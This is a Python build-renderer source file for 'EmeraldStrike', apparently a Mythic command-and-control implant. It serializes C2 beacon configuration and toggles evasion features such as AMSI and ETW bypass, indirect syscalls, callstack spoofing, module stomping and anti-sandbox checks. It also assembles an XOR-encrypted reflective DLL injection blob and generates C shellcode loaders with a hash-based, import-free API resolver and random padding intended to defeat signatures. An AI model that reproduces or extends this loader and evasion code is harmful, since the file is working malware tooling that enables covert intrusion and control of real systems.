"""EmeraldStrike shared build renderer (single source of truth).

Imports cleanly with only stdlib + pydantic + jinja2 — no Mythic container
dependencies. Used by both the Mythic builder (agent_functions/builder.py) and
the standalone CLI (agent_code/build.py).

Owns:
  - COMMANDS: registry of every command name -> its INCLUDE_CMD_X macro
    (built by reading agent_code/include/config.h).
  - Config: pydantic model of every stamped build option.
  - render_config: jinja2 render of templates/config.h.j2 (byte-equivalent to
    the old %PLACEHOLDER% string stamping for identical inputs).
  - assemble_rdi: stage-0 RDI blob per the frozen descriptor contract.
  - build_wrapper_c: zero-RWX PE wrapper source (RW alloc -> copy -> XOR
    decrypt -> RX flip -> jump).
"""

import re
import struct
import secrets
from pathlib import Path
from typing import Literal, Optional

from jinja2 import Environment, FileSystemLoader
from pydantic import BaseModel, Field

# ── Paths ──────────────────────────────────────────────────────────────────
_AGENT_CODE_DIR = Path(__file__).resolve().parent.parent / "agent_code"
TEMPLATES_DIR = _AGENT_CODE_DIR / "templates"
INCLUDE_CONFIG_H = TEMPLATES_DIR / "config.h.j2"   # registry reads the template (config.h is rendered output)

# ── Frozen RDI blob contract ────────────────────────────────────────────────
# Stage-0 blob layout: bootstrap || descriptor || xor(dll).
# Descriptor (little-endian): u32 magic, u32 dll_size, u8 xor_key,
# u8 version, u16 flags.
RDI_MAGIC = 0x53524449          # "IDRS"
RDI_VERSION = 1
RDI_FLAGS = 0
# Frozen contract (docs/specs/rdi-bootstrap.md): 16-byte descriptor, DLL
# bytes start at descriptor+16. Fields are 12 bytes; the last 4 are
# reserved zero padding so the stage-1 offset stays a clean 16.
RDI_DESCRIPTOR_SIZE = 16

TRANSPORT_DEFINES = {
    "http": "#define HTTP_TRANSPORT",
    "smb": "#define SMB_TRANSPORT",
    "azure_blob": "#define AZURE_BLOB_TRANSPORT",
}


def _load_commands() -> "dict[str, str]":
    """Registry: lowercase command name -> INCLUDE_CMD_X macro.

    Built from the INCLUDE_CMD_* defines in agent_code/include/config.h
    (commented or not — same regex the old builder used), in file order.
    This is the single source of truth for command selection stamping.
    """
    text = INCLUDE_CONFIG_H.read_text(encoding="utf-8", errors="replace")
    registry: "dict[str, str]" = {}
    for macro in re.findall(r"#\s*define\s+(INCLUDE_CMD_\w+)", text):
        name = macro[len("INCLUDE_CMD_"):].lower()
        registry.setdefault(name, macro)
    return registry


COMMANDS: "dict[str, str]" = _load_commands()


# ── Config model ───────────────────────────────────────────────────────────
class EvasionFlags(BaseModel):
    """Evasion knobs, one field per switch. Mirrors the Mythic build params."""
    amsi: bool = True
    etw: bool = True
    cleanup: bool = True
    # Guardrails: six independent pre-flight checks (c5bb5c3). Each maps 1:1
    # to an INCLUDE_GUARDRAIL_* define emitted in build_evasion_defines.
    guardrail_pre_sleep: bool = False
    guardrail_computational_delay: bool = False
    guardrail_anti_debug: bool = False
    guardrail_domain_joined: bool = False
    guardrail_anti_sandbox: bool = False
    guardrail_anti_emulation: bool = False
    hellshall: bool = True
    indirect_syscalls: bool = True
    callstack_spoof: bool = False
    module_stomp: bool = False
    module_shift: bool = False          # accepted, ignored (shift path retired)
    beacon_gate: bool = True
    fork_and_run: bool = False
    # Extra knobs mirrored from the Mythic build parameters so the rendered
    # define block is identical to the old builder's for identical inputs.
    stomppe: bool = True
    obfuscate: bool = False
    userwx: bool = False
    smartinject: bool = True
    hash_resolution: Literal["dynamic", "static"] = "dynamic"
    http_library: Literal["wininet", "winhttp"] = "wininet"
    spoof_mode: Literal["none", "wmi", "rpc", "custom"] = "none"
    spoof_module: str = ""
    module_overload: bool = False


class Config(BaseModel):
    """Every option the renderer stamps into config.h. All defaulted so
    partial CLI builds work."""
    uuid: str = ""                     # 36 chars, zero-padded by renderer
    aes_key: bytes = b"\x00" * 32      # exactly 32 bytes
    host: str = ""
    port: int = 80
    use_ssl: bool = False
    headers: list[str] = Field(default_factory=list)   # raw header strings
    user_agent: str = "Mozilla/5.0"
    get_uri: str = "index"
    post_uri: str = "data"
    query_param: str = "q"
    proxy_host: str = ""
    proxy_port: int = 8080
    proxy_user: str = ""
    proxy_pass: str = ""
    smb_pipename: str = ""             # SMB transport
    azure_endpoint: str = ""           # Azure blob transport
    azure_container: str = ""
    azure_sas: str = ""
    interval_s: int = 10
    jitter_pct: int = 23
    killdate: int = 0
    pre_sleep: int = 0                 # guardrails delay (s) before first C2 contact
    transport: Literal["http", "smb", "azure_blob"] = "http"
    commands: list[str] = Field(default_factory=list)  # lowercase cmd names
    injection_technique: Literal["crt", "apc", "section", "cascade", "custom"] = "crt"
    sleep_mask: Literal["none", "default", "ekko", "udrl"] = "default"
    evasion: EvasionFlags = Field(default_factory=EvasionFlags)
    debug: bool = False
    obf_xk: Optional[int] = None       # None => randomize per build
    obf_xm: Optional[int] = None
    obf_salt: Optional[int] = None
    loader_type: Literal["reflective", "udrl-vs"] = "reflective"
    # Pre-rendered define strings (the builder computes them; the CLI can too)
    sleepmask_coff_define: str = ""
    clr_bootstrap_define: str = ""
    bof_bootstrap_define: str = ""


# ── Config blob serialization (big-endian, matches agent parser) ──────────
def _pack_string(s) -> bytes:
    if isinstance(s, str):
        s = s.encode("utf-8")
    return struct.pack(">I", len(s)) + s


def config_bytes(cfg: Config) -> bytes:
    """Serialize the C2 config blob. Byte-identical to the old builder's
    _serialize_config for identical inputs (big-endian packing, 36-byte
    zero-padded uuid, 32-byte AES key, transport tail per profile)."""
    buf = b""

    uuid_bytes = cfg.uuid.encode("utf-8")[:36].ljust(36, b"\x00")
    buf += uuid_bytes

    aes_key = (cfg.aes_key or b"")[:32].ljust(32, b"\x00")
    buf += aes_key

    buf += struct.pack(">I", int(cfg.interval_s) * 1000)
    buf += struct.pack(">I", int(cfg.jitter_pct))
    buf += struct.pack(">I", int(cfg.killdate))
    # Guardrails pre-sleep seconds (packed position must match the agent's
    # parse_config: after killdate, before the transport branch).
    buf += struct.pack(">I", int(cfg.pre_sleep))

    if cfg.transport == "http":
        host = cfg.host
        if "://" in host:
            host = host.split("://", 1)[1]
        if host.endswith("/"):
            host = host[:-1]
        buf += _pack_string(host)

        buf += struct.pack(">I", int(cfg.port))
        buf += struct.pack("B", 1 if cfg.use_ssl else 0)

        ua = cfg.user_agent or "Mozilla/5.0"
        for h in cfg.headers:
            if h:
                ua = h
                break
        buf += _pack_string(ua)

        buf += _pack_string(cfg.get_uri)
        buf += _pack_string(cfg.post_uri)
        buf += _pack_string(cfg.query_param)

        if cfg.proxy_host:
            buf += struct.pack("B", 1)
            buf += _pack_string(cfg.proxy_host)
            buf += struct.pack(">I", int(cfg.proxy_port))
            buf += _pack_string(cfg.proxy_user)
            buf += _pack_string(cfg.proxy_pass)
        else:
            buf += struct.pack("B", 0)

    elif cfg.transport == "smb":
        buf += _pack_string(cfg.smb_pipename)

    elif cfg.transport == "azure_blob":
        # Mirrors the AZURE_BLOB_TRANSPORT branch of parse_config exactly:
        # host, container, sas - all length-prefixed strings.
        buf += _pack_string(cfg.azure_endpoint)
        buf += _pack_string(cfg.azure_container)
        buf += _pack_string(cfg.azure_sas)

    return buf


# ── Evasion define block ───────────────────────────────────────────────────
def build_evasion_defines(cfg: Config) -> str:
    """Port of the old builder's _build_evasion_defines — same define set,
    same order, same conditions, for byte-identical rendered output."""
    ev = cfg.evasion
    defines: "list[str]" = []

    mask_type = cfg.sleep_mask
    if cfg.loader_type == "udrl-vs":
        mask_type = "udrl"
    mask_map = {
        "none": "MASK_NONE",
        "default": "MASK_DEFAULT",
        "ekko": "MASK_EKKO",
        "udrl": "MASK_UDRL",
    }
    defines.append(f"#define SLEEP_MASK_TYPE {mask_map.get(mask_type, 'MASK_DEFAULT')}")

    inject_map = {
        "crt": "INJECT_CRT", "apc": "INJECT_APC", "section": "INJECT_SECTION",
        "custom": "INJECT_CUSTOM", "cascade": "INJECT_CASCADE",
    }
    defines.append(
        f"#define INJECTION_TECHNIQUE {inject_map.get(cfg.injection_technique, 'INJECT_CRT')}")

    if ev.cleanup and cfg.loader_type != "udrl-vs":
        defines.append("#define INCLUDE_EVASION_CLEANUP")

    if ev.stomppe:
        defines.append("#define INCLUDE_EVASION_STOMPPE")

    if ev.obfuscate:
        defines.append("#define INCLUDE_EVASION_OBFUSCATE")

    if ev.userwx:
        defines.append("#define EVASION_USERWX")

    if ev.smartinject:
        defines.append("#define INCLUDE_EVASION_SMARTINJECT")

    if ev.amsi:
        defines.append("#define INCLUDE_EVASION_AMSI")

    if ev.etw:
        defines.append("#define INCLUDE_EVASION_ETW")

    if ev.beacon_gate:
        defines.append("#define BEACON_GATE_ENABLED 1")

    if ev.indirect_syscalls:
        defines.append("#define INCLUDE_EVASION_HELLSHALL")
        if ev.hash_resolution == "dynamic":
            defines.append("#define HH_HASH_DYNAMIC")

    if ev.http_library == "wininet":
        defines.append("#define USE_WININET")
    else:
        defines.append("#define USE_WINHTTP")

    # Callstack spoofing (x64 only - desync/SilentMoonwalk)
    # Not available under UDRL: the desync ROP stub assumes the standalone
    # PIC entry path, so force-none regardless of any stale UI value.
    spoof_mode = ev.spoof_mode
    if cfg.loader_type == "udrl-vs":
        spoof_mode = "none"
    spoof_map = {"none": "SPOOF_NONE", "wmi": "SPOOF_WMI",
                 "rpc": "SPOOF_RPC", "custom": "SPOOF_CUSTOM"}
    defines.append(f"#define CALLSTACK_SPOOF_MODE {spoof_map.get(spoof_mode, 'SPOOF_NONE')}")
    if spoof_mode != "none":
        defines.append("#define INCLUDE_EVASION_CALLSTACK_SPOOF")
        if spoof_mode == "custom" and ev.spoof_module:
            defines.append(f'#define CALLSTACK_SPOOF_CUSTOM_MODULE "{ev.spoof_module}"')

    # Module stomping (x64 only) - disabled under UDRL along with spoofing
    module_stomp = ev.module_stomp
    if cfg.loader_type == "udrl-vs":
        module_stomp = False
    if module_stomp:
        defines.append("#define INCLUDE_EVASION_MODULE_STOMP")
        # Module overloading (raw NtCreateSection SEC_IMAGE mapping, no loader /
        # VEH / debug registers). Opt-in: the overload path is newer and less
        # battle-tested than the VEH stomp (WsmSvc sacrifice crashes, fallback
        # null-call - documented in the skill reference).
        if ev.module_overload:
            defines.append("#define MODULE_STOMP_OVERLOAD 1")

    # Module shifting REMOVED (2026-11-08): the shift path re-enters the
    # loader via LoadLibraryExW while the first stomp's hardware debug
    # registers are still live, causing an unhandled #DB at the
    # RtlImageNtHeaderEx slot. It needs its own DR lifecycle rework before
    # it can come back. Flags are accepted for payload-definition
    # compatibility but never emit defines.

    # ── Guardrails (c5bb5c3): six independent pre-flight checks ──
    guardrail_map = {
        "guardrail_pre_sleep": "INCLUDE_GUARDRAIL_PRE_SLEEP",
        "guardrail_computational_delay": "INCLUDE_GUARDRAIL_COMPUTATIONAL_DELAY",
        "guardrail_anti_debug": "INCLUDE_GUARDRAIL_ANTI_DEBUG",
        "guardrail_domain_joined": "INCLUDE_GUARDRAIL_DOMAIN_JOINED",
        "guardrail_anti_sandbox": "INCLUDE_GUARDRAIL_ANTI_SANDBOX",
        "guardrail_anti_emulation": "INCLUDE_GUARDRAIL_ANTI_EMULATION",
    }
    for flag, macro in guardrail_map.items():
        if getattr(ev, flag, False):
            defines.append(f"#define {macro}")

    return "\n".join(defines)


# ── Renderer ───────────────────────────────────────────────────────────────
def render_config(cfg: Config) -> str:
    """Render templates/config.h.j2 into the complete stamped config.h.

    Output contains one line per registered command (a `#define INCLUDE_CMD_X`
    or a `// #undef INCLUDE_CMD_X`) — same shape as the old stamped config.h so
    regex-based tests keep working.
    """
    hex_bytes = ", ".join(f"0x{b:02x}" for b in config_bytes(cfg))
    selected = {c.lower() for c in cfg.commands}
    command_lines = [(macro, name in selected) for name, macro in COMMANDS.items()]

    env = Environment(
        loader=FileSystemLoader(str(TEMPLATES_DIR)),
        trim_blocks=True,
        lstrip_blocks=True,
        keep_trailing_newline=True,
        autoescape=False,
    )
    tmpl = env.get_template("config.h.j2")
    return tmpl.render(
        transport_define=TRANSPORT_DEFINES[cfg.transport],
        config_hex=hex_bytes,
        command_lines=command_lines,
        evasion_defines=build_evasion_defines(cfg),
        sleepmask_coff_define=cfg.sleepmask_coff_define,
        clr_bootstrap_define=cfg.clr_bootstrap_define,
        bof_bootstrap_define=cfg.bof_bootstrap_define,
    )


# ── RDI blob assembly ──────────────────────────────────────────────────────
def assemble_rdi(bootstrap: bytes, dll: bytes) -> bytes:
    """Build the stage-0 blob: `bootstrap || descriptor || xor(dll)`.

    The bootstrap is used as-is (its linkage places `_rdi_stage_end` — and
    therefore the descriptor — exactly at its last byte). The XOR key is
    fresh per build (random 1..255). The DLL is every byte XOR'd with it.
    """
    if not bootstrap:
        raise ValueError("empty RDI bootstrap")
    if not dll:
        raise ValueError("empty DLL payload")
    xor_key = secrets.randbelow(255) + 1          # 1..255, nonzero, per-build
    descriptor = struct.pack("<II", RDI_MAGIC, len(dll))
    descriptor += bytes([xor_key, RDI_VERSION])
    descriptor += struct.pack("<H", RDI_FLAGS)
    descriptor += b"\x00\x00\x00\x00"    # reserved: DLL starts at +16 (frozen)
    assert len(descriptor) == RDI_DESCRIPTOR_SIZE
    encrypted = bytes(b ^ xor_key for b in dll)
    return bootstrap + descriptor + encrypted


# ── Embedded bootstrap header (W3/migrate) ──────────────────────────────────
def render_bootstrap_header(bootstrap: bytes) -> str:
    """Render the RDI bootstrap as an include/es_bootstrap.h-shaped string.

    Emits the bootstrap bytes as a C array plus an ES_BOOTSTRAP_SIZE define,
    so W3 (cmd_migrate) can embed the stage-0 blob in the DLL image and
    re-compose [bootstrap][descriptor][XOR image] for a target process.
    """
    if not bootstrap:
        raise ValueError("empty RDI bootstrap")
    lines = [
        "#ifndef EMERALDSTRIKE_ES_BOOTSTRAP_H",
        "#define EMERALDSTRIKE_ES_BOOTSTRAP_H",
        "",
        f"#define ES_BOOTSTRAP_SIZE {len(bootstrap)}",
        "",
        "// RDI stage-0 bootstrap (rendered by build/esbuild.py; P2 W1)",
        "static const unsigned char ES_BOOTSTRAP_BYTES[ES_BOOTSTRAP_SIZE] = {",
    ]
    for i in range(0, len(bootstrap), 16):
        chunk = ", ".join(f"0x{b:02x}" for b in bootstrap[i:i + 16])
        lines.append(f"    {chunk},")
    lines += [
        "};",
        "",
        "#endif // EMERALDSTRIKE_ES_BOOTSTRAP_H",
    ]
    return "\n".join(lines) + "\n"


# ── Zero-RWX PE wrapper source ─────────────────────────────────────────────
def _djb2(s: bytes, key: int = 5381) -> int:
    h = key
    for c in s:
        h = ((h * 33) + c) & 0xFFFFFFFF
    return h


def build_wrapper_c(shellcode: bytes, output_type: str = "exe") -> str:
    """Generate the zero-RWX PE wrapper C source for a (XOR-encrypted at rest)
    shellcode blob.

    Stub flow: VirtualAlloc(PAGE_READWRITE) -> memcpy_ -> xor_decrypt_ ->
    VirtualProtect(PAGE_EXECUTE_READ) -> jump. Never RWX: the RDI blob never
    writes its own pages (agent data lives in the mapped DLL image the
    bootstrap allocates separately), so RX is safe after the copy+decrypt.

    Per-build randomization (XOR key + layout pad) happens here.
    """
    XOR_KEY = secrets.randbelow(254) + 1          # 1..254, nonzero, per-build
    sc_xored = bytes(b ^ XOR_KEY for b in shellcode)
    sc_array = ", ".join(f"0x{b:02x}" for b in sc_xored)

    # Per-build wrapper pad: random-length random bytes shift the PE
    # layout and break byte-identity between wrapped exes of the same
    # shellcode - generic signatures can't key on a stable offset.
    pad_len = 512 + secrets.randbelow(4096)
    pad_bytes = secrets.token_bytes(pad_len)
    pad_array = ", ".join(f"0x{b:02x}" for b in pad_bytes)

    # Export-name hashes for the import-free resolver (djb2, key 5381).
    # Computed here so the wrapper ships no import table at all.
    h_k32 = _djb2(b"kernel32.dll")
    h_alloc = _djb2(b"VirtualAlloc")
    h_protect = _djb2(b"VirtualProtect")

    import_free_prologue = f"""
// ── Import-free resolver (no IAT, no CRT) ──────────────────────────────────
// Everything is found by walking the loader's own structures: PEB -> Ldr ->
// InMemoryOrder module list -> kernel32 -> export directory. Names are
// compared by hash, so the wrapper contains no import names and no strings.
typedef unsigned long long u64_;
typedef unsigned int u32_;
typedef unsigned short u16_;
typedef unsigned char u8_;
typedef int i32_;
typedef unsigned long long ULONG_PTR_;
typedef void* pv_;

#define H_KERNEL32  0x{h_k32:08x}u
#define H_ALLOC     0x{h_alloc:08x}u
#define H_PROTECT   0x{h_protect:08x}u

static u32_ hsh(const char* s) {{
    u32_ h = 5381u;
    while (*s) h = (h * 33u) + (u8_)(*s++);
    return h;
}}

static u32_ hsh_w(const u16_* s, u16_ n) {{
    u32_ h = 5381u;
    for (u16_ i = 0; i < n; i++) {{
        u16_ c = s[i];
        if (c >= 'A' && c <= 'Z') c += 32;          // module names: fold case
        h = (h * 33u) + (u8_)c;
    }}
    return h;
}}

static pv_ find_export(u64_ base, u32_ want) {{
    u8_* p = (u8_*)base;
    u32_ lfanew = *(u32_*)(p + 0x3C);
    u8_* nt = p + lfanew;
    u32_ exp_rva = *(u32_*)(nt + 0x88);             // PE32+: DataDirectory[0]
    if (!exp_rva) return (pv_)0;
    u8_* e = p + exp_rva;
    u32_ n_names  = *(u32_*)(e + 0x18);
    u32_ fn_rva   = *(u32_*)(e + 0x1C);
    u32_ nm_rva   = *(u32_*)(e + 0x20);
    u32_ ord_rva  = *(u32_*)(e + 0x24);
    u32_* names   = (u32_*)(p + nm_rva);
    u16_* ords    = (u16_*)(p + ord_rva);
    u32_* funcs   = (u32_*)(p + fn_rva);
    for (u32_ i = 0; i < n_names; i++) {{
        const char* nm = (const char*)(p + names[i]);
        if (hsh(nm) == want) return (pv_)(p + funcs[ords[i]]);
    }}
    return (pv_)0;
}}

static u64_ find_kernel32(void) {{
    u64_ peb;
    __asm__ volatile("movq %%gs:0x60, %0" : "=r"(peb));
    u64_ ldr = *(u64_*)(peb + 0x18);                 // PEB->Ldr
    u64_ head = ldr + 0x20;                          // InMemoryOrderModuleList head
    u64_ link = *(u64_*)head;                        // first InMemoryOrderLinks
    while (link != head) {{
        u64_ entry = link - 0x10;                    // links sit at +0x10 in the entry
        u64_ base = *(u64_*)(entry + 0x30);          // DllBase
        u16_ nlen = *(u16_*)(entry + 0x58);          // BaseDllName.Length (bytes)
        u64_ nbuf = *(u64_*)(entry + 0x60);          // BaseDllName.Buffer
        if (base && nbuf && nlen && nlen <= 64) {{
            if (hsh_w((const u16_*)nbuf, (u16_)(nlen / 2)) == H_KERNEL32)
                return base;
        }}
        link = *(u64_*)(entry + 0x10);               // next InMemoryOrderLinks
    }}
    return 0;
}}

static void* memcpy_(void* dst, const void* src, u64_ n) {{
    u8_* d = (u8_*)dst; const u8_* s = (const u8_*)src;
    while (n--) *d++ = *s++;
    return dst;
}}

static void xor_decrypt_(u8_* buf, u64_ len, u8_ key) {{
    for (u64_ i = 0; i < len; i++) buf[i] ^= key;
}}
"""

    if output_type == "dll":
        # CRT-free wrapper for DLL output. Imports stay (a shared object has
        # to bind through its own IAT) but the mingw CRT string table is gone.
        # Zero-RWX: RW alloc, copy, XOR decrypt, RX flip, jump.
        return f"""// CRT-free zero-RWX wrapper for DLL output.
typedef unsigned long long SIZE_T_;
typedef unsigned long DWORD_;
typedef int BOOL_;
typedef void* LPVOID_;
typedef void* HINSTANCE_;
__declspec(dllimport) LPVOID_ __stdcall VirtualAlloc(LPVOID_ lpAddress,
    SIZE_T_ dwSize, DWORD_ flAllocationType, DWORD_ flProtect);
__declspec(dllimport) BOOL_ __stdcall VirtualProtect(LPVOID_ lpAddress,
    SIZE_T_ dwSize, DWORD_ flNewProtect, DWORD_* lpflOldProtect);
static void* memcpy_(void* dst, const void* src, SIZE_T_ n) {{
    unsigned char* d = (unsigned char*)dst;
    const unsigned char* s = (const unsigned char*)src;
    while (n--) *d++ = *s++;
    return dst;
}}

static void xor_decrypt_dll_(unsigned char* buf, SIZE_T_ len, unsigned char key) {{
    for (SIZE_T_ i = 0; i < len; i++) buf[i] ^= key;
}}

static unsigned char shellcode[] = {{ {sc_array} }};
static const unsigned char build_pad[] = {{ {pad_array} }};
static void execute_shellcode(void) {{
    volatile unsigned char pad_sink = build_pad[(sizeof(build_pad)) - 1];
    (void)pad_sink;
    LPVOID_ mem = VirtualAlloc((LPVOID_)0, (SIZE_T_)sizeof(shellcode),
                               (DWORD_)0x3000, (DWORD_)0x04 /*PAGE_READWRITE*/);
    if (!mem) return;
    memcpy_(mem, shellcode, (SIZE_T_)sizeof(shellcode));
    xor_decrypt_dll_((unsigned char*)mem, (SIZE_T_)sizeof(shellcode), (unsigned char){XOR_KEY});
    DWORD_ old;
    VirtualProtect(mem, (SIZE_T_)sizeof(shellcode), (DWORD_)0x20 /*PAGE_EXECUTE_READ*/, &old);
    ((void(*)())mem)();
}}
BOOL_ __stdcall DllMain(HINSTANCE_ hDll, DWORD_ dwReason, LPVOID_ lpReserved) {{
    if (dwReason == 1) execute_shellcode();
    return (BOOL_)1;
}}
"""

    return f"""{import_free_prologue}

// NOTE: fn_alloc MUST return a pointer. Returning int truncates the
// allocation address to 32 bits (compiler emits movsxd on the result) and the
// copy loop then writes to a sign-extended garbage address (dump-verified AV
// write to 0xFFFFFFFF96390000).
typedef void* (*fn_alloc)(void*, unsigned long long, unsigned long, unsigned long);
typedef int (*fn_protect)(void*, unsigned long long, unsigned long, unsigned long*);

static unsigned char shellcode[] = {{ {sc_array} }};
// build-randomisation pad: unreferenced-data entropy, kept for layout shift
static const unsigned char build_pad[] = {{ {pad_array} }};
void mainCRTStartup(void) {{
    volatile unsigned char pad_sink = build_pad[(sizeof(build_pad)) - 1];
    (void)pad_sink;
    u64_ k32 = find_kernel32();
    if (!k32) return;
    fn_alloc pAlloc = (fn_alloc)find_export(k32, H_ALLOC);
    fn_protect pProtect = (fn_protect)find_export(k32, H_PROTECT);
    if (!pAlloc || !pProtect) return;
    // Zero-RWX: allocate RW, copy, decrypt, then flip to RX and jump. The RDI
    // blob never writes its own pages (agent data lives in the mapped DLL
    // image the bootstrap allocates separately), so RX is safe post-decrypt.
    void* mem = (void*)pAlloc((void*)0, (unsigned long long)sizeof(shellcode),
                              0x3000 /*MEM_COMMIT|MEM_RESERVE*/, 0x04 /*RW*/);
    if (!mem) return;
    memcpy_(mem, shellcode, (unsigned long long)sizeof(shellcode));
    xor_decrypt_((u8_*)mem, (u64_)sizeof(shellcode), (u8_){XOR_KEY});
    unsigned long old = 0;
    pProtect(mem, (unsigned long long)sizeof(shellcode), (unsigned long)0x20 /*PAGE_EXECUTE_READ*/, &old);
    ((void(*)())mem)();
}}
"""